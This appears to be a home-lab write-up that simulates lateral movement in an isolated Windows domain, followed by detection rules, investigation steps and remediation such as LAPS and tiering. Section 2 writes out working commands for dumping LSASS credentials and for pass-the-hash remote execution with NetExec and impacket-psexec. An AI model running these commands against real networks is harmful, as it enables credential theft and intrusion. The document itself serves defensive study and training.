# Attack Simulation 04 — Lateral Movement

> ⚠️ **Authorized lab only.** `corp.local` is an isolated lab I own.

| | |
|---|---|
| **ATT&CK** | T1021.002 (SMB/Admin Shares), T1003.001 (LSASS), T1550.002 (Pass-the-Hash), T1570 (Lateral Tool Transfer), T1569.002 (Service Execution) |
| **Attacker** | `KALI01`, holding a credential from an earlier stage |
| **Path** | `WKS01` (foothold) → harvest creds → `FS01` (Tier 1 server) |
| **Detections** | DET-0010 (LSASS), DET-0011 (PowerShell), DET-0009 (PsExec/service), DET-0017 (tier violation) |
| **Seeded weakness** | W4 — a workstation local-admin password reused before LAPS |

## 1. Objective

Demonstrate the classic post-foothold movement: dump credentials from a compromised endpoint and
**reuse** them to access another host — and show how **LAPS + tiering** break the technique while the
SIEM detects each step.

## 2. Methodology

### 2.1 Credential harvesting on the foothold (`WKS01`)
With local admin on `WKS01`, dump LSASS to recover cached/logged-on credentials:
```powershell
# Living-off-the-land LSASS dump (no external tool dropped)
rundll32.exe C:\Windows\System32\comsvcs.dll, MiniDump <lsass_pid> C:\Temp\l.dmp full
# (Mimikatz sekurlsa::logonpasswords is the classic equivalent)
```
This yields, e.g., the local Administrator hash and any domain creds cached on the box.

### 2.2 Reuse the credential (Pass-the-Hash)
If the local Administrator password is **shared** across machines (W4 — pre-LAPS), the hash unlocks
other hosts:
```bash
# NetExec - validate the hash across the subnet, then execute
nxc smb 10.10.20.0/24 -u Administrator -H <NTLM_hash>
nxc smb 10.10.20.20 -u Administrator -H <NTLM_hash> -x "whoami"     # FS01
```

### 2.3 Execute remotely (PsExec-style)
```bash
impacket-psexec -hashes :<NTLM_hash> Administrator@10.10.20.20
# or wmiexec / smbexec for quieter variants
```
The attacker now has a shell on `FS01` — lateral movement from Tier 2 to Tier 1.

## 3. Detection

Each step is observable; the chain is the story:

| Step | Signal | Event | Detection |
|---|---|---|---|
| LSASS dump | process opens lsass with dump rights | Sysmon 10 | **DET-0010** (critical) |
| LOLBin used | `rundll32 comsvcs.dll MiniDump` | Sysmon 1 / 4688 | DET-0011 (cmdline) |
| PtH auth | network logon with NTLM | 4624 Type 3, 4776 | supporting |
| PsExec | `PSEXESVC` pipe + new service | Sysmon 17/18, 7045 | **DET-0009** |
| Tier break | admin logon on a server from a workstation chain | 4624 + enrichment | DET-0017 |

**Example Wazuh alert (DET-0010):**
```
Rule 100011 (level 14) - DET-0010 LSASS memory read by C:\Windows\System32\rundll32.exe on WKS01
  MITRE: T1003.001
```
**Example (DET-0009):**
```
Rule 100009 (level 12) - DET-0009 Lateral movement: PsExec-style named pipe on FS01
  MITRE: T1021.002, T1569.002
```

## 4. Investigation

1. **DET-0010 (LSASS) on `WKS01`** — highest priority. Confirm `SourceImage` (`rundll32.exe`) and
   that a dump file was written (Sysmon 11 in `\Temp\`). Assume all creds on `WKS01` are stolen.
2. **Pivot to the credential.** Which accounts were logged on to `WKS01`? Those are now compromised.
3. **DET-0009 on `FS01`** — correlate timing: the same actor moved WKS01→FS01. Confirm via the
   `PSEXESVC` pipe + 7045 service + 4624 Type 3 from WKS01's context.
4. **Determine blast radius.** Where else does that local-admin hash work? (Pre-LAPS: everywhere.)
5. **Contain:** isolate `WKS01` and `FS01`, disable the reused account, begin IR.

## 5. Remediation

| Control | Why it breaks this attack |
|---|---|
| **Windows LAPS** | Every machine gets a **unique, rotating** local-admin password → a dumped hash unlocks *one* host, not the fleet. Single highest-impact fix for PtH. |
| **Tiered admin model** | Domain/Tier 1 admins never log on to Tier 2 → no high-value creds to harvest on workstations (DET-0017 alerts on violations). |
| **Protected Users + Credential Guard** | Removes cached plaintext/NTLM for sensitive accounts; LSASS protections (RunAsPPL) blunt dumping. |
| **SMB signing + disable admin shares where feasible** | Raises the bar for remote execution. |
| **Network segmentation** | Tier 2→Tier 1 RDP denied; east-west SMB constrained (pfSense) → fewer reachable targets, more choke points to monitor. |
| **Detect** | DET-0009/0010/0011/0017 with auto-isolation on DET-0010. |

### Verification
After LAPS + tiering: the dumped local-admin hash fails on every other host (`nxc` → `STATUS_LOGON_FAILURE`),
no Tier 0/1 creds are present on `WKS01` to steal, and any attempt still trips DET-0010. Evidence:
`Screenshots/sim04-*`.

## 6. Interview soundbite

> "Lateral movement is usually credential reuse, not an exploit. Dump LSASS on one box, replay the
> hash to the next. LAPS kills the shared-local-admin path by making every machine's password unique,
> and tiering ensures there are no domain-admin creds sitting on a workstation to steal in the first
> place. Detection-wise, LSASS handle access (Sysmon 10) and the PsExec named pipe are the giveaways."
